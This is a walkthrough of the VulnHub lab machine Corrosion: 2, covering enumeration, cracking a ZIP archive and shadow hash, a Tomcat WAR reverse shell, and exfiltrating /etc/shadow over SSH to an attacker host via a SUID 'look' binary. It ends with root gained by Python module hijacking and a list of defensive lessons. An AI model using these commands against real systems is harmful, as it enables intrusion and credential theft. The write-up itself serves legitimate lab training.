
# Corrosion: 2 — VulnHub CTF Walkthrough

> **Platform:** VulnHub  
> **Target:** Corrosion: 2  
> **Difficulty:** Medium  
> **Focus Areas:** Network Reconnaissance, Web Enumeration, Credential Discovery, Initial Access, Linux Privilege Escalation  
> **Objective:** Obtain root access to the target machine and retrieve the final flag.

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Web Enumeration](#2-web-enumeration)
3. [Credential Discovery](#3-credential-discovery)
4. [Initial Access](#4-initial-access)
5. [Post-Exploitation](#5-post-exploitation)
6. [Privilege Escalation](#6-privilege-escalation)
7. [Root Flag](#7-root-flag)
8. [Attack Path Summary](#8-attack-path-summary)
9. [Key Skills & Tools](#9-key-skills--tools)

---

## 1. Reconnaissance

### 1.1 Host Discovery

The first step was identifying active hosts in the local virtual network.

```bash
sudo netdiscover -r 192.168.56.0/24
```

**Result:**

The target machine was discovered at:

```text
Target IP: 192.168.56.111
```

> **Note:** IP addresses may differ depending on the virtual network configuration.

### 1.2 Port Scanning and Service Enumeration

A full TCP port scan was performed to identify open ports and running services.

```bash
sudo nmap -sV -p- 192.168.56.111
```

**Results:**

```text
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3
80/tcp   open  http    Apache httpd 2.4.41 (Ubuntu)
8080/tcp open  http    Apache Tomcat 9.0.53
```

**Initial observations:**

- SSH service available on port 22.
- Apache web server running on port 80.
- Apache Tomcat running on port 8080.

The Tomcat service was selected for further enumeration.

---

## 2. Web Enumeration

### 2.1 Directory and File Discovery

Gobuster was used to enumerate directories and files on the Tomcat web server.

```bash
gobuster dir \
  --url http://192.168.56.111:8080/ \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt \
  -x php,txt,html,js,zip
```

![Gobuster results](./src/gobuster.png)

**Findings:**

The scan revealed two interesting resources:

- `readme.txt`
- `backup.zip`

### 2.2 Analyzing readme.txt

The discovered `readme.txt` file contained a hint indicating that the password belonging to the user `randy` was hidden somewhere on the server.

![readme.txt](./src/readmetxt.png)

This suggested that further investigation of the exposed files and backup resources was necessary.

### 2.3 Discovering the Backup Archive

An archive named `backup.zip` was discovered.

Attempting to extract it revealed that the archive was password-protected.

![Password-protected backup.zip](./src/backupzip.png)

---

## 3. Credential Discovery

### 3.1 Cracking the ZIP Archive

The `fcrackzip` utility was used to perform a dictionary-based password attack against the archive.

```bash
fcrackzip -D \
  -p /usr/share/wordlists/rockyou.txt \
  -u backup.zip
```

![fcrackzip results](./src/fcrackzip.png)

**Result:**

The archive password was successfully recovered:

```text
@administrator_hi5
```

After extracting the archive, its contents were examined.

### 3.2 Extracting Tomcat Credentials

The extracted archive contained a `tomcat-users.xml` configuration file.

The file revealed Tomcat Manager credentials:

![Tomcat users configuration](./src/admin-gui.png)

**Discovered credentials:**

```xml
<role rolename="manager-gui"/>
<user username="manager"
      password="melehifokivai"
      roles="manager-gui"/>

<role rolename="admin-gui"/>
<user username="admin"
      password="melehifokivai"
      roles="admin-gui,manager-gui"/>
```

The credentials provided access to the Tomcat Manager interface.

### 3.3 Accessing Tomcat Manager

The following credentials were used to authenticate to the Tomcat Manager application:

```text
URL:      http://192.168.56.111:8080/manager/html
Username: manager
Password: melehifokivai
```

**Result:**

Authentication was successful.

![Successful Tomcat Manager login](./src/managerlogin.png)

The Manager interface exposed an application deployment feature, which could be used to deploy a WAR application.

This provided a potential path to initial access.

---

## 4. Initial Access

### 4.1 Preparing a Reverse Shell WAR

A reverse shell WAR application was prepared using the reference from:

[InternalAllTheThings — Reverse Shell Cheat Sheet](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/#war)

![Reverse shell WAR reference](./src/swisskyrepo_rev_shell.png)

The WAR application was configured to connect back to the attacking machine.

> **Important:** The reverse shell callback address must be set to the attacker's IP address, and the listening port must match the configured listener.

### 4.2 Deploying the WAR Application

The prepared WAR file was uploaded through the Tomcat Manager interface:

```text
http://192.168.56.111:8080/manager/html
```

![WAR deployment interface](./src/war.png)

Before triggering the deployed application, a Netcat listener was started on the attacking machine:

```bash
nc -lvnp 4444
```

The deployed application was then accessed through:

```text
http://192.168.56.111:8080/rev
```

![Deployed reverse shell application](./src/rev.png)

### 4.3 Obtaining the Reverse Shell

The listener received an incoming connection from the target machine.

![Reverse shell connection](./src/ncat.png)

A basic shell was obtained successfully.

To improve shell interaction, a Python pseudo-terminal was spawned:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**Result:**

Initial access to the target system was established through the Tomcat application deployment functionality.

---

## 5. Post-Exploitation

### 5.1 User Flag Discovery

After obtaining shell access, the filesystem was enumerated.

The first flag was discovered in the `randy` home directory:

```text
/home/randy/
```

![User flag](./src/usertxt.png)

**User flag:**

```text
ca73a018ae6908a7d0ea5d1c269ba4b6
```

### 5.2 Investigating User Files

An additional file named `note.txt` was discovered.

![note.txt](./src/note.png)

The note contained information related to access restrictions affecting the `randy` home directory.

Another interesting file was identified:

```text
randombase64.py
```

![randombase64.py](./src/randombase64.png)

The script became relevant during the privilege escalation investigation.

### 5.3 Accessing the jaye Account

Further investigation suggested that the credentials recovered from the Tomcat configuration might have been reused by another local account.

An SSH login was attempted using the `jaye` account and the previously discovered password:

```bash
ssh jaye@192.168.56.111
```

**Credentials:**

```text
Username: jaye
Password: melehifokivai
```

**Result:**

SSH authentication was successful.

![SSH login as jaye](./src/jaye.png)

This demonstrated credential reuse between services/accounts.

### 5.4 Discovering the SUID Binary

While enumerating the `jaye` home directory, an executable named `look` was discovered:

```text
/home/jaye/Files/look
```

The binary had the SUID permission bit set.

A SUID executable runs with the effective privileges of its owner. Since this binary was owned by root, its behavior required further investigation.

The `look` utility can read files when executed with sufficient privileges.

According to [GTFOBins — look](https://gtfobins.github.io/gtfobins/look/), the SUID configuration can potentially be abused to read arbitrary files.

---

## 6. Privilege Escalation

### 6.1 Reading /etc/shadow

The discovered SUID binary was used to access the system password database.

```bash
/usr/bin/look '' /etc/shadow
```

Alternatively, if executing the binary from its directory:

```bash
cd /home/jaye/Files

./look '' /etc/shadow
```

The empty search prefix allows the utility to display matching lines without restricting the output to a specific prefix.

![Reading /etc/shadow](./src/shadow.png)

**Result:**

The contents of `/etc/shadow` were successfully retrieved, exposing password hashes for local accounts.

### 6.2 Extracting the randy Password Hash

The relevant password hash was extracted from the output and saved for offline password analysis.

The original workflow used SSH to transfer the output to the attacking machine:

```bash
LFILE=/etc/shadow

./look '' "$LFILE" | ssh lizard@192.168.56.108 \
  "cat >> ~/hashall.txt"
```

On the attacking machine, the hash belonging to `randy` was extracted:

```bash
grep '^randy:' hashall.txt > hash.txt
```

![randy password hash](./src/randyhash.png)

### 6.3 Cracking the Password Hash

John the Ripper was used to perform an offline dictionary attack against the extracted hash.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Result:**

The password for the `randy` account was recovered:

```text
07051986randy
```

### 6.4 SSH Access as randy

The recovered credentials were used to establish an SSH session:

```bash
ssh randy@192.168.56.111
```

![SSH login as randy](./src/sshrandy.png)

### 6.5 Enumerating Sudo Permissions

The available sudo privileges were enumerated:

```bash
sudo -l
```

![sudo -l output](./src/sudoLRandy.png)

**Result:**

The output indicated that `randy` was allowed to execute the following Python script with elevated privileges:

```text
/home/randy/randombase64.py
```

This script became the next privilege escalation target.

### 6.6 Analyzing the Python Script

The script was inspected:

```bash
cat /home/randy/randombase64.py
```

![randombase64.py](./src/randombase64.png)

**Key observation:**

The script imports a Python module named `base64`.

This introduced a potential Python module hijacking attack vector.

If the imported module can be modified by the current user, arbitrary code may execute when the script is launched with root privileges.

### 6.7 Identifying the Python Module

The location of the imported module was identified:

```bash
locate base64.py
```

![Python base64 module location](./src/base64py.png)

The relevant module was:

```text
/usr/lib/python3.8/base64.py
```

Its permissions were inspected:

```bash
ls -l /usr/lib/python3.8/base64.py
```

![base64.py permissions](./src/lsalbase64py.png)

**Security observation:**

The ability to modify this module is essential for this attack path. A writable Python module imported by a privileged script can enable arbitrary code execution in the context of that script.

### 6.8 Python Module Hijacking

The `base64.py` module was modified to execute a shell command when imported.

```bash
nano /usr/lib/python3.8/base64.py
```

The following code was added:

```python
import os
os.system("/bin/bash")
```

![Modified base64.py](./src/editbase64py.png)

When the privileged script imports `base64`, the injected code is executed.

### 6.9 Obtaining Root Access

The Python script was executed through sudo:

```bash
sudo /usr/bin/python3.8 /home/randy/randombase64.py
```

The password for `randy` was supplied when prompted:

```text
07051986randy
```

![Root shell obtained](./src/rootaccess.png)

**Result:**

The Python module hijacking technique provided a root-level shell.

Root privileges were confirmed by checking the current identity:

```bash
whoami
id
```

Expected privilege context:

```text
root
uid=0(root)
```

---

## 7. Root Flag

After obtaining root access, the final flag was retrieved from the root home directory.

```bash
cd /root
cat root.txt
```

![Root flag](./src/roottxt.png)

**Result:**

Root flag successfully retrieved.

**CTF status: Completed — Root Access Obtained.**

---

## 8. Attack Path Summary

The following sequence summarizes the compromise path:

```text
Network Discovery
       |
       v
Port Scanning and Service Enumeration
       |
       v
Tomcat Web Enumeration
       |
       v
Discovery of backup.zip
       |
       v
ZIP Password Recovery
       |
       v
Tomcat Credentials Discovery
       |
       v
Tomcat Manager Authentication
       |
       v
WAR Application Deployment
       |
       v
Initial Access — Reverse Shell
       |
       v
Discovery of SUID look Binary
       |
       v
Read /etc/shadow
       |
       v
Password Hash Extraction
       |
       v
Offline Password Cracking
       |
       v
SSH Access as randy
       |
       v
Sudo Permissions Enumeration
       |
       v
Python Module Hijacking
       |
       v
Root Access
       |
       v
Root Flag
```

---

## 9. Key Skills & Tools

### Skills Demonstrated

- Network reconnaissance and service enumeration.
- Web application and directory enumeration.
- Password-protected archive analysis.
- Credential discovery and authentication testing.
- Tomcat Manager application deployment analysis.
- Reverse shell establishment and shell handling.
- Linux post-exploitation enumeration.
- SUID binary security analysis.
- Password hash extraction and offline cracking.
- Sudo permission assessment.
- Python module hijacking analysis.
- Linux privilege escalation.

### Tools Used

| Tool | Purpose |
|---|---|
| Netdiscover | Host discovery |
| Nmap | Port and service scanning |
| Gobuster | Web directory enumeration |
| fcrackzip | ZIP password recovery |
| Netcat | Reverse shell listener |
| SSH | Remote access |
| John the Ripper | Password hash cracking |
| GTFOBins | Linux privilege escalation reference |
| Python | Shell handling and module analysis |

---

## Conclusion

The Corrosion: 2 machine demonstrated how multiple security weaknesses can be chained to compromise a Linux host.

The attack began with network reconnaissance and web enumeration, followed by the discovery of a password-protected backup archive containing Tomcat credentials. Access to the Tomcat Manager interface enabled deployment of a reverse shell application.

Further post-exploitation revealed a SUID-enabled `look` binary, which allowed access to `/etc/shadow`. After recovering and cracking the `randy` password hash, the investigation identified a privileged Python script and a writable imported module. Python module hijacking ultimately resulted in root access.

### Main Security Lessons

- Avoid exposing sensitive backup archives through web services.
- Do not store reusable credentials in configuration backups.
- Restrict access to Tomcat Manager and secure administrative credentials.
- Review SUID binaries and remove unnecessary privileged executables.
- Protect `/etc/shadow` and enforce appropriate file permissions.
- Avoid granting sudo permissions to scripts that import user-writable modules.
- Ensure system Python libraries are owned by trusted administrators and are not writable by unprivileged users.

---

**Platform:** VulnHub  
**Machine:** Corrosion: 2  
**Status:** Completed  
**Final Outcome:** Root Access Obtained
